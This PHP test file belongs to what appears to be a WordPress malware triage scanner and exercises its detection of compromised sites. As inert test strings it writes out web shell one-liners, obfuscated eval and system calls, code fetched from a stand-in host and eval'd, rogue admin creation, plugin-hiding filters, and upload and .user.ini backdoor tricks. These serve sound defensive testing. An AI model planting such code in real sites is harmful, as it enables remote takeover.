<?php
// Dependency-free test runner. Samples are inert strings: they are parsed, never included or executed.

namespace WPTriage\Tests;

use WPTriage\BehaviorAnalyzer;
use WPTriage\ChecksumClient;
use WPTriage\Cli;
use WPTriage\DatabaseAuditor;
use WPTriage\Indicators;
use WPTriage\MysqlDatabase;
use WPTriage\Progress;
use WPTriage\Report;
use WPTriage\Scanner;
use WPTriage\Site;
use WPTriage\SqliteDatabase;
use WPTriage\Util;

error_reporting(E_ALL);
spl_autoload_register(function ($class) {
    if (strpos($class, 'WPTriage\\') === 0 && strpos($class, 'Tests') === false) {
        require dirname(__DIR__) . '/src/' . substr($class, 9) . '.php';
    }
});

final class FakeClient extends ChecksumClient
{
    public $coreFiles = [];
    public $pluginFiles = [];

    public function __construct()
    {
    }

    public function core(string $version, string $locale): array
    {
        return ['status' => self::OK, 'files' => $this->coreFiles];
    }

    public function plugin(string $slug, string $version): array
    {
        return isset($this->pluginFiles[$slug]) ? ['status' => self::OK, 'files' => $this->pluginFiles[$slug]] : ['status' => self::MISSING];
    }

    public function theme(string $slug, string $version): array
    {
        return ['status' => self::MISSING];
    }
}

$passed = 0;
$failed = [];
function check(string $name, bool $ok): void
{
    global $passed, $failed;
    if ($ok) {
        $passed++;
    } else {
        $failed[] = $name;
    }
}

function rules(array $hits): array
{
    return array_column($hits, 'rule');
}

function severityOf(array $hits, string $rule): ?string
{
    foreach ($hits as $hit) {
        if ($hit['rule'] === $rule) {
            return $hit['severity'];
        }
    }
    return null;
}

function put(string $root, string $rel, string $content): void
{
    $abs = $root . '/' . $rel;
    if (!is_dir(dirname($abs))) {
        mkdir(dirname($abs), 0777, true);
    }
    file_put_contents($abs, $content);
}

function removeTree(string $dir): void
{
    foreach (scandir($dir) as $name) {
        if ($name === '.' || $name === '..') {
            continue;
        }
        $path = $dir . '/' . $name;
        is_dir($path) && !is_link($path) ? removeTree($path) : unlink($path);
    }
    rmdir($dir);
}

// Behavior: malicious patterns
$analyzer = new BehaviorAnalyzer();
$bad = [
    'eval request' => ['<?php eval($_POST["x"]);', 'BEH-CODE-EXEC', 'critical'],
    'eval through variable' => ['<?php $a = $_GET["x"]; $b = $a; eval($b);', 'BEH-CODE-EXEC', 'critical'],
    'eval decoded' => ['<?php eval(base64_decode("cGhwaW5mbygpOw=="));', 'BEH-EVAL-PAYLOAD', 'critical'],
    'eval remote' => ['<?php $c = file_get_contents("https://example.invalid/p.txt"); eval($c);', 'BEH-EVAL-PAYLOAD', 'critical'],
    'command' => ['<?php system($_REQUEST["c"]);', 'BEH-COMMAND', 'critical'],
    'backticks' => ['<?php $c = $_GET["c"]; echo `$c`;', 'BEH-COMMAND', 'critical'],
    'qualified name' => ['<?php \\shell_exec($_COOKIE["c"]);', 'BEH-COMMAND', 'critical'],
    'request function' => ['<?php $_GET["f"]($_GET["a"]);', 'BEH-DYNAMIC-CALL', 'critical'],
    'split name' => ['<?php $f = "sys" . "tem"; $f($_GET["c"]);', 'BEH-DYNAMIC-CALL', 'critical'],
    'reversed name' => ['<?php $f = strrev("metsys"); $f($_POST["c"]);', 'BEH-DYNAMIC-CALL', 'critical'],
    'encoded name' => ['<?php $f = base64_decode("c3lzdGVt"); $f($_POST["c"]);', 'BEH-DYNAMIC-CALL', 'critical'],
    'callback' => ['<?php array_map("system", $_GET);', 'BEH-CALLBACK', 'critical'],
    'callback through trim' => ['<?php $f = trim($_POST["f"]); call_user_func($f, "x");', 'BEH-CALLBACK', 'critical'],
    'eval through helper' => ['<?php $c = my_decode($_POST["c"]); eval($c);', 'BEH-CODE-EXEC', 'critical'],
    'callback request' => ['<?php call_user_func($_GET["f"], "x");', 'BEH-CALLBACK', 'critical'],
    'foreach taint' => ['<?php foreach ($_POST as $k => $v) { eval($v); }', 'BEH-CODE-EXEC', 'critical'],
    'closure use' => ['<?php $c = $_GET["c"]; add_action("init", function () use ($c) { system($c); });', 'BEH-COMMAND', 'critical'],
    'include request' => ['<?php include $_GET["page"];', 'BEH-INCLUDE-REQUEST', 'high'],
    'php input' => ['<?php eval(file_get_contents("php://input"));', 'BEH-CODE-EXEC', 'critical'],
    'write code' => ['<?php file_put_contents("x.php", $_POST["d"]);', 'BEH-WRITE-CODE', 'high'],
    'upload path' => ['<?php move_uploaded_file($_FILES["f"]["tmp_name"], $_POST["to"]);', 'BEH-UPLOAD-PATH', 'high'],
    'preg eval' => ['<?php preg_replace("/x/e", $y, $z);', 'BEH-PREG-EVAL', 'high'],
    'hide plugin' => ['<?php add_filter("all_plugins", function ($p) { unset($p["x/x.php"]); return $p; });', 'BEH-HIDE-PLUGIN', 'high'],
    'create admin' => ['<?php if ($_COOKIE["k"]) { $id = wp_create_user("a", "b", "c@example.invalid"); (new WP_User($id))->set_role("administrator"); }', 'BEH-CREATE-ADMIN', 'high'],
    'cookie helper admin' => ['<?php function _gcookie($n) { return $_COOKIE[$n] ?? ""; } function go() { if (_gcookie("c") === "au") { $id = wp_create_user(_gcookie("u"), _gcookie("p"), _gcookie("e")); $u = new WP_User($id); $u->set_role("administrator"); } }', 'BEH-CREATE-ADMIN', 'high'],
    'named hide filter' => ['<?php function h($p) { unset($p["x/x.php"]); return $p; } add_filter("all_plugins", "h");', 'BEH-HIDE-PLUGIN', 'high'],
    'curl js proxy' => ['<?php header("Content-Type: text/javascript"); $c = curl_init("https://example.invalid"); $b = curl_exec($c); echo $b;', 'BEH-JS-PROXY', 'high'],
    'js proxy' => ['<?php header("Content-Type: application/javascript"); $r = wp_remote_get("https://example.invalid/x"); echo wp_remote_retrieve_body($r);', 'BEH-JS-PROXY', 'high'],
];
foreach ($bad as $name => [$code, $rule, $severity]) {
    check("detects {$name}", severityOf($analyzer->analyze($code), $rule) === $severity);
}

// Behavior: legitimate patterns must stay quiet
$good = [
    'method named exec' => '<?php $db->exec($_POST["sql"]); Foo::system($_GET["x"]);',
    'declared function' => '<?php function exec($a) { return $a; }',
    'literal command' => '<?php exec("ls -la");',
    'escaped argument' => '<?php exec("convert " . escapeshellarg($_GET["f"]));',
    'integer cast helper' => '<?php system("job " . intval($_GET["id"]));',
    'isset guard' => '<?php if (isset($_GET["a"])) { echo "ok"; } include __DIR__ . "/a.php";',
    'document root include' => '<?php include $_SERVER["DOCUMENT_ROOT"] . "/config.php";',
    'plain base64' => '<?php echo base64_decode($stored);',
    'safe callback' => '<?php array_map("trim", $_POST);',
    'comment mention' => "<?php // eval(\$_POST['x']); system(\$_GET['c']);\necho 1;",
    'string mention' => '<?php echo "eval($_POST) is bad";',
    'taint cleared' => '<?php $a = $_GET["x"]; $a = "safe"; system($a);',
    'allowlist lookup' => '<?php $k = $_GET["k"]; $cb = $handlers[$k]; call_user_func($cb); include $paths[$k];',
    'closure callback' => '<?php $v = $_POST["v"]; $o = array_map(function ($x) use ($v) { return $x . $v; }, $list);',
    'method callable' => '<?php $m = $_GET["m"]; call_user_func([$app, $m]);',
    'prefixed callable' => '<?php $m = $_GET["m"]; call_user_func("Ajax::do_" . $m);',
    'prefixed include' => '<?php $p = $_GET["p"]; include WP_PLUGIN_DIR . "/" . $p;',
    'dir include' => '<?php $p = $_GET["p"]; require __DIR__ . "/views/" . $p . ".php";',
    'method plugin filter' => '<?php add_filter("all_plugins", [$this, "describe"]); function other($a) { unset($a[0]); }',
    'unrelated admin literal' => '<?php function a() { return $_POST["x"]; } function b() { wp_create_user("u", "p", "e"); } function c() { return "administrator"; }',
    'unrelated js header' => '<?php function a() { header("Content-Type: text/javascript"); echo "x"; } function b() { $r = wp_remote_get("https://example.invalid"); return $r; }',
    'callback from settings lookup' => '<?php $view = $_POST["view"]; $fields = get_fields($view); foreach ($fields as $id => $field) { $v = call_user_func($field["filter"], $id); }',
    'separate functions' => '<?php function a() { $v = $_GET["x"]; return 1; } function b($v) { eval($v); }',
];
foreach ($good as $name => $code) {
    $serious = array_filter($analyzer->analyze($code), function ($h) {
        return in_array($h['severity'], ['critical', 'high'], true);
    });
    check("quiet on {$name}", $serious === []);
}

// Helpers
check('inert guard', Util::isInertPhp("<?php\n// Silence is golden.\n"));
check('inert exit', Util::isInertPhp("<?php exit; ?>"));
check('not inert', !Util::isInertPhp('<?php echo 1;'));
check('strips terminal escapes', strpos(Util::clean("a\033[2Jb"), "\033") === false);
check('strips bidi', strpos(Util::clean("a\xE2\x80\xAEb"), "\xE2\x80\xAE") === false);
$config = Site::parseConfig("<?php define('DB_NAME', 'site'); define( 'DB_HOST', 'localhost:3307' ); define('X', getenv('X')); \$table_prefix = 'abc_';");
check('config literal', $config['defines']['DB_NAME'] === 'site' && $config['defines']['DB_HOST'] === 'localhost:3307');
check('config skips non-literal', !isset($config['defines']['X']));
check('config prefix', $config['prefix'] === 'abc_');
check('host port', MysqlDatabase::parseHost('db:3307')['port'] === 3307);
check('host socket', MysqlDatabase::parseHost('localhost:/tmp/m.sock')['socket'] === '/tmp/m.sock');
check('host ipv6', MysqlDatabase::parseHost('[::1]:3307')['host'] === '::1');
check('local host', MysqlDatabase::isLocal('127.0.0.1:3306'));
check('remote host', !MysqlDatabase::isLocal('db.example.invalid'));
$routes = MysqlDatabase::routes(MysqlDatabase::parseHost('localhost'), ['/custom/mysql.sock']);
check('localhost tries default socket first', $routes[0]['host'] === 'localhost' && $routes[0]['socket'] === null);
check('localhost falls back to found socket', $routes[1]['socket'] === '/custom/mysql.sock');
check('localhost falls back to TCP last', end($routes)['host'] === '127.0.0.1' && end($routes)['port'] === 3306);
$routes = MysqlDatabase::routes(MysqlDatabase::parseHost('localhost:3307'), []);
check('localhost TCP fallback keeps port', end($routes)['host'] === '127.0.0.1' && end($routes)['port'] === 3307);
check('explicit socket has no fallback', count(MysqlDatabase::routes(MysqlDatabase::parseHost('localhost:/tmp/m.sock'), ['/other.sock'])) === 1);
check('remote host has no fallback', count(MysqlDatabase::routes(MysqlDatabase::parseHost('db.example.invalid'), ['/other.sock'])) === 1);

// End-to-end on a synthetic site
$root = sys_get_temp_dir() . '/wptriage-test-' . bin2hex(random_bytes(4));
mkdir($root);
$clean = [
    'index.php' => "<?php echo 'front';\n",
    'wp-settings.php' => "<?php echo 'settings';\n",
    'wp-includes/version.php' => "<?php\n\$wp_version = '9.9.9';\n",
    'wp-includes/load.php' => "<?php echo 'load';\n",
    'wp-admin/admin.php' => "<?php echo 'admin';\n",
    'wp-admin/gone.php' => "<?php echo 'gone';\n",
];
$client = new FakeClient();
foreach ($clean as $path => $content) {
    put($root, $path, $content);
    $client->coreFiles[$path] = ['md5' => [md5($content)]];
}
$pluginMain = "<?php\n/* Plugin Name: Good\n * Version: 1.0\n */\necho 'good';\n";
put($root, 'wp-content/plugins/good/good.php', $pluginMain);
$client->pluginFiles['good'] = ['good.php' => ['sha256' => [hash('sha256', $pluginMain)]]];
put($root, 'wp-config.php', "<?php define('DB_NAME','x'); \$table_prefix = 'wp_';\n");

$baseline = (new Scanner($client, Indicators::load(dirname(__DIR__) . '/rules/indicators.json')))->scan(Site::detect($root), null);
check('clean site has no high findings', $baseline->findings('high') === []);
check('clean site exit code', $baseline->exitCode('high') === 0);

put($root, 'wp-includes/load.php', "<?php echo 'load'; eval(\$_POST['x']);\n");
unlink($root . '/wp-admin/gone.php');
put($root, 'wp-includes/extra.php', "<?php echo 'x';\n");
put($root, 'wp-content/plugins/good/good.php', $pluginMain . "// changed\n");
put($root, 'wp-content/plugins/good/shell.php', "<?php system(\$_GET['c']);\n");
put($root, 'wp-content/plugins/premium/premium.php', "<?php\n/* Plugin Name: Premium\n * Version: 2.0\n */\necho 'p';\n");
put($root, 'wp-content/uploads/2026/01/avatar.jpg.php', "<?php echo 1;\n");
put($root, 'wp-content/uploads/index.php', "<?php\n// Silence is golden.\n");
put($root, 'wp-content/uploads/2026/01/pic.jpg', "\xFF\xD8\xFF<?php echo 1; ?>");
put($root, 'wp-content/mu-plugins/wp-ppck-assets.php', "<?php add_action('wp_head', function () { echo 'x'; }, 1);\n");
put($root, 'wp-content/themes/t/style.css', "/* Theme Name: T\nVersion: 1 */");
put($root, 'wp-content/themes/t/js/qtt-ppck-core.php', "<?php header('Content-Type: application/javascript'); \$r = wp_remote_get('https://api-js.popcash.net/getCode'); echo wp_remote_retrieve_body(\$r);\n");
put($root, 'wp-content/.hidden.php', "<?php echo 1;\n");
put($root, 'wp-content/uploads/.htaccess', "AddHandler application/x-httpd-php .jpg\n");
put($root, '.user.ini', "auto_prepend_file=/tmp/x.php\n");
symlink('/etc', $root . '/wp-content/link-out');

$dbFile = $root . '.sqlite';
$pdo = new \PDO('sqlite:' . $dbFile);
$pdo->exec('CREATE TABLE wp_options (option_id INTEGER PRIMARY KEY, option_name TEXT, option_value TEXT)');
$pdo->exec('CREATE TABLE wp_users (ID INTEGER PRIMARY KEY, user_login TEXT, user_registered TEXT)');
$pdo->exec('CREATE TABLE wp_usermeta (umeta_id INTEGER PRIMARY KEY, user_id INTEGER, meta_key TEXT, meta_value TEXT)');
$pdo->exec('CREATE TABLE wp_posts (ID INTEGER PRIMARY KEY, post_type TEXT, post_status TEXT, post_content TEXT)');
$pdo->exec('CREATE TABLE wp_snippets (id INTEGER PRIMARY KEY, code TEXT, active INTEGER)');
$now = 1800000000;
$roles = serialize([
    'administrator' => ['name' => 'Administrator', 'capabilities' => ['manage_options' => true]],
    'subscriber' => ['name' => 'Subscriber', 'capabilities' => ['read' => true, 'promote_users' => true]],
    'shop' => ['name' => 'Shop', 'capabilities' => ['edit_users' => true]],
]);
$options = [
    'siteurl' => 'https://example.test', 'home' => 'https://evil.test', 'default_role' => 'administrator', 'users_can_register' => '1',
    'wp_user_roles' => $roles,
    'active_plugins' => serialize(['good/good.php', '../../uploads/x.php', 'removed/removed.php']),
    'cron' => serialize([1700000000 => ['bad_hook' => ['k' => ['args' => ['eval(base64_decode("x"))']]]], 'version' => 2]),
    'widget_text' => serialize([2 => ['text' => '<script src="https://evil.test/a.js"></script>']]),
    'blob' => 'eval(base64_decode("eA=="));',
    '_hdra_core' => '1',
    '_transient_cached' => '<?php cached',
    'blogname' => 'A normal site',
];
$insert = $pdo->prepare('INSERT INTO wp_options (option_name, option_value) VALUES (?, ?)');
foreach ($options as $name => $value) {
    $insert->execute([$name, $value]);
}
$pdo->exec("INSERT INTO wp_users VALUES (1,'owner','2020-01-01 00:00:00'),(2,'support_x','" . gmdate('Y-m-d H:i:s', $now - 86400) . "'),(3,'reader','2021-01-01 00:00:00'),(4,'lvl','2021-01-01 00:00:00')");
$meta = $pdo->prepare('INSERT INTO wp_usermeta (user_id, meta_key, meta_value) VALUES (?, ?, ?)');
$admin = serialize(['administrator' => true]);
foreach ([[1, 'wp_capabilities', $admin], [2, 'wp_capabilities', $admin], [3, 'wp_capabilities', serialize(['contributor' => true])], [4, 'wp_capabilities', serialize(['contributor' => true])], [4, 'wp_user_level', '10'], [99, 'wp_capabilities', $admin]] as $row) {
    $meta->execute($row);
}
$pdo->exec("INSERT INTO wp_posts VALUES (1,'post','publish','Hello'),(2,'post','publish','<iframe src=\"https://evil.test\" style=\"display:none\"></iframe>'),(3,'revision','inherit','<?php old'),(4,'wpcode','publish','if (!empty(\$_COOKIE[\"p\"])) { eval(\$_COOKIE[\"p\"]); }')");
$pdo->exec("INSERT INTO wp_snippets VALUES (1,'add_filter(\"all_plugins\", function (\$p) { unset(\$p[\"x\"]); return \$p; });',1)");
$pdo = null;

$before = [];
foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator($root, \FilesystemIterator::SKIP_DOTS)) as $f) {
    if (!$f->isLink() && $f->isFile()) {
        $before[$f->getPathname()] = md5_file($f->getPathname()) . ':' . $f->getMTime();
    }
}

$indicators = Indicators::load(dirname(__DIR__) . '/rules/indicators.json');
$site = Site::detect($root);
$report = (new Scanner($client, $indicators))->scan($site, null);
(new DatabaseAuditor(new SqliteDatabase($dbFile), $site, $indicators, $report, 30, $now))->audit();
$found = [];
foreach ($report->findings() as $finding) {
    $found[$finding->rule][] = $finding->path;
}
$expects = [
    'INT-CORE-MODIFIED' => 'wp-includes/load.php', 'INT-CORE-MISSING' => 'wp-admin/gone.php', 'INT-CORE-EXTRA' => 'wp-includes/extra.php',
    'INT-PLUGIN-MODIFIED' => 'wp-content/plugins/good/good.php', 'INT-PLUGIN-EXTRA' => 'wp-content/plugins/good/shell.php',
    'INV-UNVERIFIED-COMPONENT' => 'wp-content/plugins/premium', 'INV-PHP-IN-UPLOADS' => 'wp-content/uploads/2026/01/avatar.jpg.php',
    'INV-DOUBLE-EXTENSION' => 'wp-content/uploads/2026/01/avatar.jpg.php', 'INV-PHP-IN-MEDIA' => 'wp-content/uploads/2026/01/pic.jpg',
    'INV-MU-PLUGIN' => 'wp-content/mu-plugins/wp-ppck-assets.php', 'INV-CODE-IN-ASSET-DIR' => 'wp-content/themes/t/js/qtt-ppck-core.php',
    'INV-HIDDEN-CODE' => 'wp-content/.hidden.php', 'INV-SYMLINK' => 'wp-content/link-out', 'CFG-HTACCESS-HANDLER' => 'wp-content/uploads/.htaccess',
    'CFG-AUTO-PREPEND' => '.user.ini', 'BEH-CODE-EXEC' => 'wp-includes/load.php', 'BEH-COMMAND' => 'wp-content/plugins/good/shell.php',
    'BEH-JS-PROXY' => 'wp-content/themes/t/js/qtt-ppck-core.php', 'IOC-POPCASH-FILE-1' => 'wp-content/mu-plugins/wp-ppck-assets.php',
    'IOC-POPCASH-FILE-2' => 'wp-content/themes/t/js/qtt-ppck-core.php', 'IOC-POPCASH-API' => 'wp-content/themes/t/js/qtt-ppck-core.php',
    'DB-ROLE-ESCALATED' => 'db:wp_options/wp_user_roles', 'DB-ROLE-PRIVILEGED' => 'db:wp_options/wp_user_roles', 'DB-DEFAULT-ROLE' => 'db:wp_options/default_role',
    'DB-URL-MISMATCH' => 'db:wp_options/siteurl', 'DB-PLUGIN-TRAVERSAL' => 'db:wp_options/active_plugins', 'DB-PLUGIN-MISSING' => 'db:wp_options/active_plugins',
    'DB-CRON-PAYLOAD' => 'db:wp_options/cron/bad_hook', 'DB-OPTION-PAYLOAD' => 'db:wp_options/blob', 'IOC-OPTION-HDRA' => 'db:wp_options/_hdra_core',
    'DB-ADMIN-LIST' => 'db:wp_users/1', 'DB-ADMIN-RECENT' => 'db:wp_users/2', 'DB-ADMIN-ORPHAN' => 'db:wp_usermeta/user_id=99', 'DB-USER-LEVEL' => 'db:wp_users/4',
    'DB-POST-PAYLOAD' => 'db:wp_posts/2', 'DB-STORED-CODE' => 'db:wp_snippets/1', 'BEH-HIDE-PLUGIN' => 'db:wp_snippets/1',
];
foreach ($expects as $rule => $path) {
    check("reports {$rule} at {$path}", in_array($path, $found[$rule] ?? [], true));
}
check('stored wpcode analyzed', in_array('db:wp_posts/4', $found['BEH-CODE-EXEC'] ?? [], true));
check('external script in option', in_array('db:wp_options/widget_text', $found['DB-OPTION-PAYLOAD'] ?? [], true));
check('guard index not flagged', !in_array('wp-content/uploads/index.php', $found['INV-PHP-IN-UPLOADS'] ?? [], true));
check('verified plugin file not flagged as code', !isset($found['BEH-EVAL']));
check('transient skipped', !in_array('db:wp_options/_transient_cached', $found['DB-OPTION-PAYLOAD'] ?? [], true));
check('revision skipped', !in_array('db:wp_posts/3', $found['DB-POST-PAYLOAD'] ?? [], true));
check('normal user not admin', !in_array('db:wp_users/3', $found['DB-ADMIN-LIST'] ?? [], true));
check('compromised exit code', $report->exitCode('high') === 1);
check('unknown plugin recorded', in_array('plugin premium 2.0', $report->stats['unverified_components'], true));

$after = [];
foreach (new \RecursiveIteratorIterator(new \RecursiveDirectoryIterator($root, \FilesystemIterator::SKIP_DOTS)) as $f) {
    if (!$f->isLink() && $f->isFile()) {
        $after[$f->getPathname()] = md5_file($f->getPathname()) . ':' . $f->getMTime();
    }
}
check('scan changed no files', $before === $after);

$readOnly = new SqliteDatabase($dbFile);
$blocked = false;
try {
    $readOnly->select("UPDATE wp_options SET option_value = 'x'");
} catch (\LogicException $e) {
    $blocked = true;
}
check('database wrapper blocks writes', $blocked);
$stacked = false;
try {
    $readOnly->select('SELECT 1; DELETE FROM wp_options');
} catch (\LogicException $e) {
    $stacked = true;
}
check('database wrapper blocks stacked queries', $stacked);

$gapReport = new Report();
$gapReport->gap('offline');
check('incomplete scan is not clean', $gapReport->exitCode('high') === 3);

check('progress is live in a terminal', Progress::resolveMode(true, 'xterm', false, false) === Progress::LIVE);
check('progress is plain in a dumb terminal', Progress::resolveMode(true, 'dumb', false, false) === Progress::PLAIN);
check('progress is silent when redirected', Progress::resolveMode(false, 'xterm', false, false) === Progress::OFF);
check('progress can be forced when redirected', Progress::resolveMode(false, null, true, false) === Progress::PLAIN);
check('no-progress wins', Progress::resolveMode(true, 'xterm', true, true) === Progress::OFF);
$safe = Progress::safeDetail("evil\033[2J\x9B31m\xE2\x80\xAEname.php");
check('progress detail is printable ASCII', (bool) preg_match('/^[\x20-\x7E]+$/D', $safe));
check('progress detail is bounded', strlen(Progress::safeDetail(str_repeat('a', 500))) === Progress::DETAIL_WIDTH);

$plainStream = fopen('php://memory', 'w+');
$plainReport = (new Scanner($client, $indicators, new Progress($plainStream, Progress::PLAIN)))->scan($site, null);
rewind($plainStream);
$plainLog = (string) stream_get_contents($plainStream);
check('plain progress covers every stage', substr_count($plainLog, 'started') === Progress::STAGES);
check('plain progress has no escape codes', strpos($plainLog, "\033") === false);
check('progress does not change findings', count($plainReport->findings()) === count((new Scanner($client, $indicators))->scan($site, null)->findings()));

$liveStream = fopen('php://memory', 'w+');
$live = new Progress($liveStream, Progress::LIVE);
$live->stage('Interrupted');
$live->update(1, 2, 'file.php', true);
$live->stop();
$live->stop();
rewind($liveStream);
check('stop clears the live line', substr((string) stream_get_contents($liveStream), -4) === "\r\033[K");

removeTree($root);
unlink($dbFile);

echo "{$passed} passed, " . count($failed) . " failed\n";
foreach ($failed as $name) {
    echo "  FAILED: {$name}\n";
}
exit($failed === [] ? 0 : 1);
